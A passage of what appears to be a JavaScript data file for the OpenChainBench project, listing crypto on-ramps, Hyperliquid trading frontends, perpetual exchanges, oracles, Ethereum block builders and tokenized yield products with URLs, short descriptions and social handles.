      "MoonPay sells crypto to retail buyers through a hosted widget and an API used by wallets and dapps. The buy quote endpoint (GET /v3/currencies/{code}/buy_quote) takes a fiat amount, a payment method and a flag for whether fees are included, and returns the crypto amount, the applied price, the MoonPay fee, the network fee and any partner fee, with a short expiry. There is no country parameter on the quote: the price a caller sees depends on where the request comes from, which is why OpenChainBench labels MoonPay samples country_source=ip. Network-qualified stablecoins use codes such as usdc_base. In the on-ramp cost benchmark MoonPay is quoted directly, as one of the direct-provider cohort, and also appears inside aggregator answers as a member ramp.",
    twitter: "@moonpay",
    docs: "https://dev.moonpay.com",
    founded: 2019,
    features: ["Card, SEPA, Apple Pay, Google Pay", "buy_quote API with itemized fees", "Widget and SDK integrations"],
  },
  transak: {
    url: "https://transak.com",
    description:
      "Fiat to crypto on-ramp and off-ramp used by wallets and dapps. Public pricing endpoint takes the buyer's country as a parameter and returns an itemized fee breakdown next to the crypto amount.",
    longDescription:
      "Transak is a developer integration for buying and selling crypto with local payment methods. Its public quote endpoint (GET /api/v1/pricing/public/quotes) takes the fiat currency, the crypto and network, the amount, the payment method and a quoteCountryCode, and returns the crypto amount, the market conversion price, a total fee and a feeBreakdown array that separates Transak's own fee from the network fee. Because the country is a parameter, OpenChainBench labels Transak samples country_source=param. A staging host (api-stg.transak.com) mirrors the production API for integration tests. In the on-ramp cost benchmark Transak is quoted directly as a direct-provider row and also shows up as a member ramp inside Onramper and Meld answers.",
    twitter: "@Transak",
    docs: "https://docs.transak.com",
    founded: 2019,
    features: ["Country passed as a parameter", "Itemized feeBreakdown", "Staging host for integration tests"],
  },
  ramp: {
    url: "https://rampnetwork.com",
    description:
      "Fiat to crypto on-ramp and off-ramp with a host API. One quote call returns the crypto amount and applied fee for every payment method at once, with the asset price alongside.",
    longDescription:
      "Ramp Network provides a hosted purchase flow and a host API for wallets and applications. The quote endpoint (POST /api/host-api/v3/onramp/quote/all) takes the asset symbol in CHAIN_TOKEN form, the fiat currency and amount and the user's country code, and answers with one block per payment method (card, bank transfer, and others) containing the crypto amount in base units, the fiat value and the applied fee, plus the asset's decimals and current price. Ramp documents a rate limit of 100 requests per minute and 1000 per 15 minutes per source IP. In the on-ramp cost benchmark Ramp is a direct-provider row; its card and SEPA cells come from the same quote response.",
    twitter: "@RampNetwork",
    docs: "https://docs.rampnetwork.com",
    founded: 2018,
    features: ["All payment methods in one quote", "Asset price returned with the quote", "Documented per-IP rate limits"],
  },
  mercuryo: {
    url: "https://mercuryo.io",
    description:
      "Fiat to crypto on-ramp and payments provider with a widget rate endpoint keyed by widget id. Quotes are card-priced and resolved from the request's location.",
    longDescription:
      "Mercuryo runs a card-first on-ramp and a set of crypto payment products (spend cards, off-ramp, business payments). Its widget rate endpoint (GET /v1.6/widget/buy/rate) takes the fiat and crypto currencies, the amount, the network and a widget id, and returns the crypto amount, the rate and the fee. There is no payment-method parameter on that endpoint, so OpenChainBench records Mercuryo on the card cell only and reports the SEPA cell as no quote rather than reusing the card number. Pricing is resolved from where the request comes from (country_source=ip). Mercuryo is part of the on-ramp cost harness and appears as a member ramp inside aggregator answers; it is not a row on the SEPA headline table because it has no SEPA quote to compare.",
    twitter: "@mercuryo_io",
    founded: 2018,
    features: ["Card-first on-ramp", "Widget rate endpoint", "Spend card and off-ramp products"],
  },
  onramper: {
    url: "https://www.onramper.com",
    description:
      "Fiat on-ramp aggregator. One quote request returns a price from every member ramp (MoonPay, Transak, Banxa, Alchemy Pay and others) for the requested country and payment method.",
    longDescription:
      "Onramper sits in front of a set of on-ramp providers and returns their quotes side by side. The quotes endpoint (GET /quotes/{fiat}/{crypto}) takes the amount, the payment method and the buyer's country, and answers with an array of member quotes, each carrying the ramp name, the rate, the payout in crypto, the network fee and the transaction fee, or an error when that ramp cannot serve the request. OpenChainBench treats Onramper as the aggregator cohort: every member quote becomes a sample labelled provider=<member> and via=onramper, and Onramper's own row is the best member on the headline cell. That row is not ranked against the direct-provider rows, because the best of several ramps is a different product from one provider's own price.",
    twitter: "@Onramper",
    docs: "https://docs.onramper.com",
    founded: 2019,
    features: ["One call, every member ramp", "Country and payment method as parameters", "Per-ramp errors returned inline"],
  },
  meld: {
    url: "https://www.meld.io",
    description:
      "Fiat on-ramp and off-ramp aggregator with a single API over MoonPay, Transak, Banxa, Paybis, Coinbase and other service providers. Quotes are returned per provider for a country and payment method.",
    longDescription:
      "Meld aggregates crypto on-ramps and off-ramps behind one integration and one API key. A quote request names the buyer's country, the source fiat currency and amount, the destination crypto currency (network-qualified codes such as USDC_BASE) and the payment method type, and returns one quote per service provider with the destination amount, the exchange rate and the fee split into network, transaction and partner fees. A sandbox host (api-sb.meld.io) mirrors production. OpenChainBench scores Meld as the aggregator cohort: each provider quote becomes a sample labelled via=meld, and Meld's row on the headline cell is the best member it returned. Aggregator rows are not ranked against direct-provider rows.",
    twitter: "@realMeld",
    docs: "https://docs.meld.io",
    features: ["One API over many on-ramps", "Per-provider quotes with fee split", "Sandbox host"],
  },
  uxuy: {
    url: "https://www.uxuy.com",
    description:
      "Multi chain self custody wallet and AI stablecoin trading protocol for gasless cross chain swaps backed by Binance Labs.",
    twitter: "@uxuycom",
  },
  wunder: {
    url: "https://wundertrading.com",
    description:
      "Automated crypto trading platform with grid, DCA, signal, and TradingView bots integrated with Hyperliquid via WalletConnect.",
    twitter: "@wunder_bit",
  },
  grider: {
    url: "https://app.grider.xyz",
    description:
      "Non custodial grid trading tool for Hyperliquid that automates order placement across predefined price ranges with 24/7 execution.",
    twitter: "@griderxyz",
  },
  tradoor: {
    url: "https://tradoor0.xyz",
    description:
      "Automated market making platform for deploying one click delta neutral strategies across Hyperliquid, Extended, and HIP 3 perp DEXes.",
    twitter: "@tradoor0",
  },
  bullpenfi: {
    url: "https://bullpen.fi",
    description:
      "Non custodial multi platform trading terminal unifying Hyperliquid perps, Polymarket prediction markets, and Solana spot in one app.",
    twitter: "@BullpenFi",
  },
  "dexly-trade": {
    url: "https://dexly.trade",
    description:
      "Wallet first non custodial trading interface for Hyperliquid perps with copy trading, vaults, leaderboards, and wallet explorer.",
    twitter: "@dexlytrade",
  },
  hyperdash: {
    url: "https://hyperdash.com",
    description:
      "Advanced trading terminal for Hyperliquid offering real time analytics, portfolio tracking, and copytrading vaults.",
    twitter: "@hypurrdash",
  },
  infinex: {
    url: "https://infinex.xyz",
    description:
      "Passkey secured, non custodial crypto wallet and DeFi superapp with perpetual futures trading powered by Hyperliquid.",
    twitter: "@infinex",
  },
  liminal: {
    url: "https://liminal.money",
    description:
      "Delta neutral yield protocol on Hyperliquid that captures funding rate yield by pairing spot and perp positions on USDC deposits.",
    twitter: "@liminalmoney",
  },
  "liquid-perps": {
    url: "https://tryliquid.xyz",
    description:
      "Non custodial leveraged trading app on Hyperliquid offering perps on BTC, ETH and trending tokens with up to 150x leverage.",
    twitter: "@liquidtrading",
  },
  "lit-trade": {
    url: "https://lit.trade",
    description:
      "No KYC spot and perpetual trading frontend on Hyperliquid with on chart orders, trailing stops, and modular multi chart UI.",
    twitter: "@lit_trade",
  },
  lootbase: {
    url: "https://lootbase.com",
    description:
      "Mobile first Hyperliquid trading app rebranded as Stack offering perps up to 40x leverage with fiat ramps via MoonPay.",
    twitter: "@LootbaseX",
  },
  "mass-dot-money": {
    url: "https://mass.money",
    description:
      "Mobile first DeFi aggregator using account abstraction to unify spot, perps and tokenized stock trading across chains including Hyperliquid.",
    twitter: "@massdotmoney",
  },
  moonbot: {
    url: "https://moonbot.pro",
    description:
      "Advanced manual and automated trading terminal supporting CEXs and Hyperliquid with on chart order placement and strategy automation.",
    twitter: "@moonboteth",
  },
  rainbow: {
    url: "https://rainbow.me",
    description:
      "Self custodial Ethereum wallet whose iOS and Android apps integrate Rainbow Perps powered by Hyperliquid for up to 40x leverage trading.",
    twitter: "@rainbowdotme",
  },
  supercexy: {
    url: "https://supercexy.com",
    description:
      "Gasless mobile first frontend on Hyperliquid offering perpetual and spot trading with up to 50x leverage and a CEX style UX.",
    twitter: "@try_supercexy",
  },
  superstack: {
    description:
      "Custom built trading platform on Hyperliquid bringing institutional grade tools and capital efficiency to retail traders.",
    twitter: "@superstackxyz",
  },
  "wallet-v": {
    url: "https://walletv.io",
    description:
      "Self custodial mobile wallet that connects AI agents to automate trading on Hyperliquid and Aster.",
    twitter: "@WalletV_io",
  },
  "xtrade-protocol": {
    url: "https://xtrade.gg",
    description:
      "All in one DeFi trading terminal supporting Solana spot and Hyperliquid perpetuals with pro grade tooling for retail traders.",
    twitter: "@xtrade_gg",
  },
  "taco-trade": {
    url: "https://app.taco.trade",
    description:
      "Hyperliquid perpetuals trading interface earning builder code revenue on Hyperliquid Perps fills.",
    twitter: "@TacoTradeX",
  },
  silhouette: {
    url: "https://silhouette.exchange",
    description:
      "Privacy enforcement layer on Hyperliquid that shields order details using TEEs and encrypted relays for confidential perp trading.",
    twitter: "@silhouette_ex",
  },
  "tread-fi": {
    url: "https://tread.fi",
    description:
      "Institutional grade algorithmic trading terminal and OEMS for retail and pro traders, integrated with Hyperliquid and major CEXs.",
    twitter: "@tread_fi",
  },
  flowbot: {
    description:
      "Automated volume trading bot built to help traders earn perp DEX points and rewards on Hyperliquid without manual market making.",
    twitter: "@T0nyCrypt0",
  },
  "nautilus-trader": {
    url: "https://nautilustrader.io",
    description:
      "Open source Rust native production grade trading engine with a Hyperliquid integration for live perpetual futures execution.",
    twitter: "@NautilusTrader",
  },
  blink: {
    url: "https://www.blink.trade",
    description:
      "High-performance spot and perpetuals exchange with colocated low-latency fiber and independently verifiable sequencing. Routes Hyperliquid perp orders via a registered builder code.",
    twitter: "@Blink_Exchange",
  },

  // ─── Hyperliquid frontends registry expansion 60 → 65 (on-chain referral code cross-reference, 2026-06-28) ───
  // Identified by matching each builder address's HL referral code to a
  // public brand. Provenance lives in /opt/hl-bench/builders.json notes
  // on the HL node.
  blocksec: {
    url: "https://blocksec.com",
    description:
      "BlockSec is a blockchain security company behind the Phalcon toolchain, audits and attack monitoring. Its Anti-MEV RPC applies private transaction routing to shield Ethereum and BSC users from sandwich attacks.",
    twitter: "@BlockSecTeam",
  },
  "48club": {
    url: "https://48.club",
    description:
      "48 Club is a BNB Chain validator collective behind the KOGE token. Its Privacy RPC, successor of Puissant, routes BSC transactions privately through its own validators to prevent frontrunning.",
  },
  pancakeswap: {
    url: "https://pancakeswap.finance",
    description:
      "PancakeSwap is the largest DEX on BNB Chain. MEV Guard is its user-facing protected RPC, powered by 48 Club infrastructure and shipped as the default anti-sandwich endpoint for PancakeSwap traders.",
    twitter: "@PancakeSwap",
  },
  "defi-saver": {
    url: "https://defisaver.com",
    description:
      "DeFi Saver is a long-running DeFi management dashboard that added a Hyperliquid perps tab routing orders via a registered builder code (Hyperliquid referral code DFS).",
    twitter: "@DeFiSaver",
  },
  unitywallet: {
    url: "https://unitywallet.com",
    description:
      "UnityWallet is a self-custodial wallet with an in-app Hyperliquid perps integration that routes orders through a registered builder code (Hyperliquid referral code UNITYWALLET).",
    twitter: "@unitywallet_",
  },
  invo: {
    url: "https://invoapp.com",
    description:
      "Invo is a Hyperliquid-powered social trading mobile app supporting 170+ perp pairs with copy-trading and a registered builder code (Hyperliquid referral code INVO, 25k+ referrals).",
    twitter: "@invoapp",
  },
  marsgo: {
    url: "https://t.me/marsgo_bot",
    description:
      "MarsGO is a Telegram mini-app for crypto trading that routes Hyperliquid perp orders through a registered builder code (Hyperliquid referral code MARSGO).",
    twitter: "@MarsGOBot",
  },
  "bitget-wallet": {
    url: "https://web3.bitget.com",
    description:
      "Bitget Wallet is the self-custodial wallet by Bitget; its Hyperliquid perps integration launched Dec 2025 and routes orders through a registered builder code (Hyperliquid referral code BITGETWALLET, 3.6k+ referrals).",
    twitter: "@BitgetWallet",
  },
  perpex: {
    url: "https://perpex.co",
    description:
      "Perpex is a third-party Hyperliquid trading front-end by Celebit Ltd on web, iOS and Android, covering perps, spot, HIP-3 and HIP-4 outcome markets and copy trading of public wallets, with a 0.10% builder fee on eligible fills.",
  },
  afterbell: {
    url: "https://afterbell.pro",
    description:
      "Afterbell is a Hyperliquid trading front-end for stock, index and commodity perps (HIP-3) and crypto perps that reads each stock perp against its home exchange's session; its orders carry a registered builder code (Hyperliquid referral code AFTERBELL) at 0.03% standard, lower by 30-day volume.",
    twitter: "@Afterbell_pro",
  },
  mojo: {
    url: "https://mojo.trade",
    description:
      "MOJO is an AI trading app on web, iOS and Android where a trade is described in chat and confirmed on an order card; the orders it routes to Hyperliquid, crypto perps and HIP-3 stock perps, carry its builder code at 0.05% of notional.",
    twitter: "@MojoAI_HQ",
  },
  "true-markets": {
    url: "https://truemarkets.co",
    description:
      "True Markets is a self-custodial trading app and API for tokenized stocks, crypto and perpetuals; the perp orders it routes to Hyperliquid carry its builder code.",
    twitter: "@truemarketsco",
  },
  fiatbear: {
    url: "https://fiatbear.com",
    description:
      "FiatBear is non-custodial copy trading for Hyperliquid perps: customers approve an agent wallet and FiatBear mirrors public Hyperliquid wallets into their own account; the copied orders carry its builder code at 0.05% of notional.",
    twitter: "@FiatBearDotCom",
  },
  perpslap: {
    url: "https://perpslap.eth.limo",
    description:
      "PerpSlap is a Hyperliquid screener and trading frontend served from ENS: it screens public Hyperliquid wallet performance, makes trade cards and bridges Arbitrum USDC; the updated client requests a 0.01% builder fee on attributed perp fills, previously 0.05%.",
  },
  prow: {
    url: "https://prowdex.com",
    description:
      "Prow is a non-custodial web app for trading perps on Hyperliquid, Aster and Lighter from one account, with trading bots and prediction markets; the Hyperliquid orders it places carry its builder code.",
    twitter: "@prowdexcom",
  },
  "feel-cash": {
    url: "https://feel.cash",
    description:
      "Feel.cash is a stocks app for web, iOS and Android where users can go long or short on companies through stock perpetuals on Hyperliquid. This benchmark covers fills attributed to its builder code.",
    twitter: "@feeldotcash",
  },
  hyperpodium: {
    url: "https://hyperpodium.xyz",
    description:
      "HyperPodium is a non-custodial web app for Hyperliquid with a risk-ranked trader leaderboard, bot analysis, copy trading and a trading terminal; the orders it places carry its builder code.",
    docs: "https://hyperpodium.xyz/docs",
  },

  // ─── Perp funding venues (bench № 036) ─────────────────────────────
  bybit: {
    url: "https://www.bybit.com",
    description:
      "Bybit is one of the largest centralized derivatives exchanges, with USDT-margined linear perpetuals on hundreds of pairs and funding settled on 8 hour (some pairs 4 hour) periods.",
    twitter: "@Bybit_Official",
  },
  okx: {
    url: "https://www.okx.com",
    description:
      "OKX is a major centralized exchange whose USDT-margined perpetual swaps settle funding on variable periods (typically 8 hours), with rates capped per instrument. Its OnchainOS Market API also indexes DEX trades across 27 chains, which is the surface measured for head lag.",
    twitter: "@okx",
    docs: "https://web3.okx.com/onchainos/dev-docs/market/market-api-introduction",
  },
  paradex: {
    url: "https://www.paradex.trade",
    description:
      "Paradex is a perps-focused L2 exchange built on Starknet tech, with USD-settled perpetuals and funding accrued continuously over an 8 hour period.",
    twitter: "@paradex",
  },
  ondo: {
    url: "https://ondoperps.xyz",
    description:
      "Ondo Perps is Ondo Finance's perpetuals exchange (live since June 2026): an off-chain matching engine running in Intel SGX enclaves with on-chain custody on Ethereum and Arbitrum, USDC and Ondo tokenized stocks as collateral, and 60+ markets across US equities, ETFs, commodities, indices, FX and crypto.",
    twitter: "@OndoPerps",
    docs: "https://docs.ondoperps.xyz/",
  },
  aster: {
    url: "https://www.asterdex.com",
    description:
      "Aster is a decentralized perps exchange (ex-ApolloX, backed by YZi Labs) on BNB Chain and other EVM networks, with a Binance-compatible API and 8 hour funding periods.",
    twitter: "@Aster_DEX",
  },
  synfutures: {
    url: "https://synfutures.com",
    description:
      "SynFutures is an oAMM-based (Oyster AMM) perpetuals DEX on Base and Arbitrum. Traders open positions against a concentrated liquidity pool rather than a matching engine; any ERC-20 can be listed permissionlessly.",
    twitter: "@SynFuturesDefi",
  },
  // ─── Perp DEX valuation (bench 265 perp-pf-ratio) ─────────────
  avantis: {
    url: "https://www.veranta.xyz",
    description:
      "Avantis is a synthetic perpetuals DEX on Base covering crypto, forex and commodities. Trades settle against a USDC vault with oracle pricing; AVNT is the protocol token.",
    twitter: "@avantisfi",
  },
  apex: {
    url: "https://apex.exchange",
    description:
      "ApeX is an orderbook perpetuals exchange (ApeX Omni, formerly ApeX Pro) with omnichain deposits and off-chain matching. APEX is the protocol token.",
    twitter: "@OfficialApeXdex",
  },
  derive: {
    url: "https://derive.xyz",
    description:
      "Derive (formerly Lyra) is an options and perpetuals exchange on its own OP Stack rollup with an off-chain orderbook and on-chain settlement. DRV is the protocol token.",
    twitter: "@derivexyz",
  },
  bitget: {
    url: "https://www.bitget.com",
    description:
      "Centralised exchange with a USDT-margined perpetual futures book (Bitget Futures). On OpenChainBench as a reference row: volume, open interest and market count as reported to CoinGecko, funding from the Mobula feed.",
    twitter: "@bitgetglobal",
  },
  gate: {
    url: "https://www.gate.com",
    description:
      "Centralised exchange with a perpetual futures book (Gate Futures). On OpenChainBench as a reference row: volume, open interest and market count as reported to CoinGecko, funding from the Mobula feed.",
    twitter: "@gate_io",
  },
  kucoin: {
    url: "https://www.kucoin.com",
    description:
      "Centralised exchange with a perpetual futures book (KuCoin Futures). On OpenChainBench as a funding reference row from the Mobula feed; CoinGecko lists no derivatives entry for it, so volume and open interest are not shown.",
    twitter: "@kucoincom",
  },
  mexc: {
    url: "https://www.mexc.com",
    description:
      "Centralised exchange with a perpetual futures book (MEXC Futures). On OpenChainBench as a reference row: volume, open interest and market count as reported to CoinGecko, funding from the Mobula feed.",
    twitter: "@MEXC_Official",
  },
  deribit: {
    url: "https://www.deribit.com",
    description:
      "Centralised derivatives exchange, options and perpetual futures on BTC, ETH and a few majors. On OpenChainBench as a funding reference row from the Mobula feed; CoinGecko's figures for it are options-heavy and would not describe a perp book, so volume and open interest are not shown.",
    twitter: "@DeribitExchange",
  },
  nado: {
    url: "https://nado.xyz",
    description:
      "Nado is an orderbook perpetuals DEX on Ink, the Kraken-backed L2, with a central limit orderbook and cross-margin. No token has launched yet.",
    twitter: "@nadoHQ",
  },
  vest: {
    url: "https://vest.exchange",
    description:
      "Vest is a zk-settled perpetuals exchange listing crypto next to US equities, indices and FX perps under a {TICKER}-USD-PERP convention, with a public REST API (ticker, funding, order book) and no open-interest feed.",
    twitter: "@VestExchange",
    docs: "https://docs.vest.exchange/vest-api",
  },
  standx: {
    url: "https://standx.com",
    description:
      "StandX is a DUSD-margined perpetuals DEX on BNB Chain (13 markets in 2026-09: majors plus gold, silver, oil and a few equities) with a public market-overview endpoint carrying volume, open interest and hourly funding per market.",
    twitter: "@StandX_Official",
    docs: "https://docs.standx.com/standx-api/standx-api",
  },
  ours: {
    url: "https://ours.meme",
    description:
      "Ours v1 is a USDC-margined perpetuals DEX on BNB Smart Chain (chainId 56) where anyone can open a Pyth-priced market of up to 50x. The position fee is 0.02% when an order improves the long/short balance and 0.035% otherwise, and 1% of positive gross profit goes to the risk reserve.",
    twitter: "@OursPerp",
    docs: "https://oursperp.gitbook.io/ours-documentation/",
  },
  "lighter-rh": {
    url: "https://rh.lighter.xyz",
    description:
      "Lighter's Robinhood deployment: the same zk order-book engine as Lighter mainnet on a separate host (api.rh.lighter.xyz) with its own books, listing US equities next to crypto perps.",
    twitter: "@Lighter_xyz",
    docs: "https://apidocs.lighter.xyz/",
  },
  decibel: {
    url: "https://decibel.trade",
    description:
      "Decibel is a perpetuals DEX on Aptos with an on-chain central limit orderbook. No token has launched yet.",
    twitter: "@DecibelTrade",
  },
  kiloex: {
    url: "https://kiloex.io",
    description:
      "KiloEx is an oracle-based AMM perpetuals DEX deployed on BSC, Base and opBNB. Traders open leveraged positions against a shared liquidity pool; prices are sourced from on-chain oracles.",
    twitter: "@KiloEx_perp",
  },
  orderly: {
    url: "https://orderly.network",
    description:
      "Orderly Network is a permissionless liquidity layer for on-chain perpetuals. Front-ends (including WOOFi Pro) route orders through a shared CLOB infrastructure deployed across Arbitrum, Optimism, Polygon, Base and other chains.",
    twitter: "@OrderlyNetwork",
  },
  backpack: {
    url: "https://backpack.exchange",
    description:
      "Backpack Exchange is a regulated crypto exchange with a Solana-native perps engine, built by the team behind the Backpack wallet and Mad Lads NFTs. Offers a central limit order book with Solana settlement.",
    twitter: "@BackpackApp",
  },

  // ─── Hyperliquid HIP-3 deployers (bench № 035) ─────────────────────
  xyz: {
    url: "https://trade.xyz",
    description:
      "trade.xyz operates the largest HIP-3 builder-deployed dex on Hyperliquid: 70+ tokenized US equity, index, and commodity perp markets under the xyz namespace, collecting a deployer fee on every fill.",
    chains: ["hyperliquid"],
    features: [
      "Tokenized US equity perps (AAPL, TSLA, NVDA and 70+ markets)",
      "Index and commodity perpetuals",
      "HIP-3 namespace xyz on HyperCore",
      "Deployer fee collected via the on-chain deployerFee field",
    ],
  },
  vntl: {
    url: "https://ventuals.com",
    description:
      "Ventuals runs pre-IPO valuation perpetuals on Hyperliquid under the vntl HIP-3 namespace: traders price private company valuations (MAG7-style baskets and single names) rather than listed stock.",
    twitter: "@ventuals",
    chains: ["hyperliquid"],
    features: [
      "Pre-IPO valuation perpetual markets",
      "HIP-3 namespace vntl on HyperCore",
      "Deployer fee collected via the on-chain deployerFee field",
    ],
  },
  cash: {
    url: "https://dreamcash.io",
    description:
      "Dreamcash operates the cash HIP-3 namespace on Hyperliquid, deploying tokenized equity and ETF perp markets that complement its mobile trading app (which also routes orders with a registered builder code).",
    twitter: "@Dreamcash",
    chains: ["hyperliquid"],
    parent: "dreamcash",
    features: [
      "Tokenized equity and ETF perpetuals",
      "HIP-3 namespace cash on HyperCore",
      "Deployer fee collected via the on-chain deployerFee field",
    ],
  },
  km: {
    url: "https://kinetiq.xyz",
    description:
      "Markets by Kinetiq is the HIP-3 dex of Kinetiq, the Hyperliquid liquid staking protocol; it deploys equity and index basket perp markets under the km namespace.",
    chains: ["hyperliquid"],
    features: [
      "Equity and index basket perpetuals",
      "HIP-3 namespace km on HyperCore",
      "Operated by the Kinetiq liquid staking team",
    ],
  },
  hyna: {
    url: "https://hyena.trade",
    description:
      "HyENA is a USDe-margined perp dex on Hyperliquid built by the Based team with Ethena support, running under the hyna HIP-3 namespace.",
    chains: ["hyperliquid"],
    features: [
      "USDe collateral perpetual markets",
      "HIP-3 namespace hyna on HyperCore",
      "Built by the Based team with Ethena support",
    ],
  },
  flx: {
    url: "https://usefelix.xyz",
    description:
      "Felix Exchange is the HIP-3 dex of Felix, the Hyperliquid-native lending and stablecoin protocol; it deploys commodity and macro perp markets under the flx namespace.",
    chains: ["hyperliquid"],
    features: [
      "Commodity and macro perpetuals",
      "HIP-3 namespace flx on HyperCore",
      "Operated by the Felix protocol team",
    ],
  },
  para: {
    url: "https://paragon.trade",
    description:
      "Paragon turns crypto-native indices (BTC dominance, TOTAL2, OTHERS) into perpetual futures on Hyperliquid under the para HIP-3 namespace, settled in USDC with cross-margin.",
    twitter: "@tradeparagon",
    chains: ["hyperliquid"],
    features: [
      "Crypto index perpetuals (BTC.D, TOTAL2, OTHERS)",
      "HIP-3 namespace para on HyperCore",
      "Deployer fee collected via the on-chain deployerFee field",
    ],
  },

  // ─── Perp DEX cohort (perps hub /perps) ───
  drift: {
    url: "https://drift.trade",
    description:
      "Solana perp DEX with hybrid AMM/orderbook model, sub-second matching via Anchor program.",
    twitter: "@DriftProtocol",
  },
  edgex: {
    url: "https://edgex.exchange",
    description:
      "StarkEx-settled perp DEX with low taker fees and a documented public REST API.",
    twitter: "@edgex_exchange",
  },
  extended: {
    url: "https://extended.exchange",
    description:
      "Starknet perp DEX (formerly X10) with order book matching and instant withdrawals via STARK proofs.",
    twitter: "@ExtendedExchange",
  },
  aevo: {
    url: "https://aevo.xyz",
    description:
      "OP Stack perp DEX with deep options support, event-driven flow.",
    twitter: "@aevoxyz",
  },
  pacifica: {
    url: "https://pacifica.fi",
    description:
      "Solana perp DEX optimized for high-frequency trading, oracle-anchored funding.",
    twitter: "@pacifica_fi",
  },
  variational: {
    url: "https://variational.io",
    description:
      "Arbitrum P2P derivatives venue with pre-computed quote sizes for institutional flow.",
    twitter: "@variational_io",
  },
  ostium: {
    url: "https://app.ostium.com",
    description:
      "Arbitrum-based perp DEX specialized in RWA exposure including FX, commodities and indices.",
    twitter: "@ostium_app",
  },
  grvt: {
    url: "https://grvt.io",
    description:
      "zkSync hybrid CEX/DEX perp venue with privacy-preserving order matching.",
    twitter: "@grvt_io",
  },

  // ─── Oracles (bench № 082 oracle-freshness) ───────────────────
  pyth: {
    url: "https://www.pyth.network",
    description:
      "Pull-based oracle network publishing sub-second price updates through the Hermes service; consumers post the signed update onchain only when they need it. Prices are contributed by exchanges and market makers.",
    twitter: "@PythNetwork",
  },
  redstone: {
    url: "https://www.redstone.finance",
    description:
      "Modular oracle delivering signed price packages every few seconds through its data gateway, consumed push or pull. The freshness bench reads the primary-prod feed keyless.",
    twitter: "@redstone_defi",
  },

  // ─── Ethereum block builders (bench № 085) ────────────────────
  // Attribution rows come from the extraData self-label each builder
  // stamps into its blocks. Where no legal entity is public, the
  // description says so instead of guessing.
  titan: {
    url: "https://www.titanbuilder.xyz",
    description:
      "Dominant private Ethereum block builder, self-labeled `Titan (titanbuilder.xyz)` in block extraData. Regularly builds around half of all MEV-Boost blocks and also operates the Titan relay.",
    twitter: "@titanbuilderxyz",
  },
  quasar: {
    url: "https://quasar.win",
    description:
      "Ethereum block builder self-described as neutral and non-censoring, second-largest by extraData share. The operating entity is not publicly named; identity rests on the `quasar` extraData self-label and the quasarbuilder.eth fee recipient.",
    twitter: "@QuasarBuilder",
  },
  eureka: {
    url: "https://eurekalabs.xyz",
    description:
      "Ethereum block builder by Eureka Labs, founded late 2024 and backed by a $6.7M seed round (Spark Capital, Collider Ventures) to develop programmable blocks. Attributed via the `eureka` extraData self-label.",
    twitter: "@EurekaBuilder",
  },
  buildernet: {
    url: "https://buildernet.org",
    description:
      "Decentralized block-building network initiated by Flashbots, with Beaverbuild and Nethermind among the early node operators. Blocks are built inside TEEs by multiple operators and carry the `BuilderNet` extraData tag; conceived as the mutualized counterweight to private-builder concentration.",
  },
  beaverbuild: {
    url: "https://beaverbuild.org",
    description:
      "Pseudonymous Ethereum block builder that dominated block building through 2023-2024 alongside rsync. Labels its blocks `beaverbuild.org` in extraData; no legal entity is publicly identified.",
    twitter: "@beaverbuild",
  },
  btcs: {
    url: "https://www.btcs.com/builder/",
    description:
      "Builder+ is the Ethereum block-building operation of BTCS Inc., a Nasdaq-listed blockchain infrastructure company (NodeOps staking, Builder+, Imperium DeFi). Attributed via the `Builder+` extraData self-label.",
    twitter: "@NasdaqBTCS",
  },
  bobthebuilder: {
    url: "https://bobthebuilder.xyz",
    description:
      "Pseudonymous Ethereum block builder, self-labeled `bob-the-builder` in block extraData with the bob-the-builder.eth fee recipient. No operating entity is publicly identified; identity rests on the extraData self-label.",
    twitter: "@0xb0bthebuilder",
  },
  vanilla: {
    url: "https://ethereum.org/en/developers/docs/mev/",
    description:
      "Not a company: blocks whose extraData is empty or carries an execution client's default tag (geth, reth, nethermind, besu, erigon), meaning the proposer built the block locally instead of outsourcing to a MEV-Boost builder. The live measure of how much of Ethereum still self-builds.",
  },
  other: {
    url: "https://github.com/ChainBench/OpenChainBench/tree/main/harnesses/evm-block-builders",
    description:
      "Aggregate long-tail bucket, not a single provider. On the block-builder bench it collects blocks whose extraData tag is not in the curated attribution table; every raw string is logged so named rows can be added as the table grows.",
  },

  // ─── RWA yield tokens (bench 089 rwa-yield-accuracy) ─────────
  usdy: {
    url: "https://ondo.finance/usdy",
    description:
      "Ondo USDY is a yield-bearing tokenized U.S. Treasury note that accrues in price (rUSDY is its rebasing wrapper); issued on Ethereum, Solana, Aptos and Sui. Delivered yield on bench 089 is read from Ondo's on-chain oracle rather than Ethereum totalSupply to avoid bridge-flow noise.",
    twitter: "@OndoFinance",
    docs: "https://docs.ondo.finance/",
  },
  ousg: {
    url: "https://ondo.finance/ousg",
    description:
      "Ondo OUSG is a tokenized short-term U.S. Treasury fund. NAV appreciation model: the share price grows daily as yield accrues. Delivered yield on bench 089 is read from Ondo's on-chain oracle (Aave IPriceOracle interface).",
    twitter: "@OndoFinance",
    docs: "https://docs.ondo.finance/",
  },
  ustb: {
    url: "https://superstate.com/ustb",
    description:
      "Superstate USTB is a tokenized short-duration U.S. Treasury fund. NAV-accrual model, share price published on-chain via a Chainlink NAV feed. Delivered yield on bench 089 reads the Chainlink feed at latest and t-30d blocks.",
    twitter: "@superstateinc",
    docs: "https://superstate.com/legal",
  },
  paxg: {
    url: "https://paxos.com/paxgold/",
    description:
      "PAX Gold (PAXG) is Paxos's tokenized gold, one token per fine troy ounce held in London vaults, issued natively on Ethereum and Solana. On bench 278 its Solana depth is measured against USDC through Jupiter.",
    twitter: "@Paxos",
    docs: "https://docs.paxos.com/",
  },
  buidl: {
    url: "https://securitize.io/blackrock",
    description:
      "BUIDL is BlackRock's USD Institutional Digital Liquidity Fund, a tokenized money-market fund issued through Securitize at a fixed $1.00 per unit with dividends paid in new units. Transfer-restricted: bench 278 lists its Solana mint (close to a billion dollars) as having no open market.",
    twitter: "@Securitize",
    docs: "https://securitize.io/learn/press/blackrock-launches-first-tokenized-fund-buidl-on-the-ethereum-network",
  },
  "syrup-usdc": {
    url: "https://syrup.fi",
    description:
      "Maple SyrupUSDC is an ERC-4626 vault whose underlying is a book of institutional USDC loans. Not a T-bill wrapper. Yield reflects loan-book performance. Delivered yield on bench 089 reads convertToAssets(1 share) at latest and t-30d blocks and compares to the pool's base APY (excludes SYRUP token rewards).",
    twitter: "@maplefinance",
    docs: "https://maplefinance.gitbook.io/maple/",
  },
  "kava-official": {
    url: "https://www.kava.io",
    description:
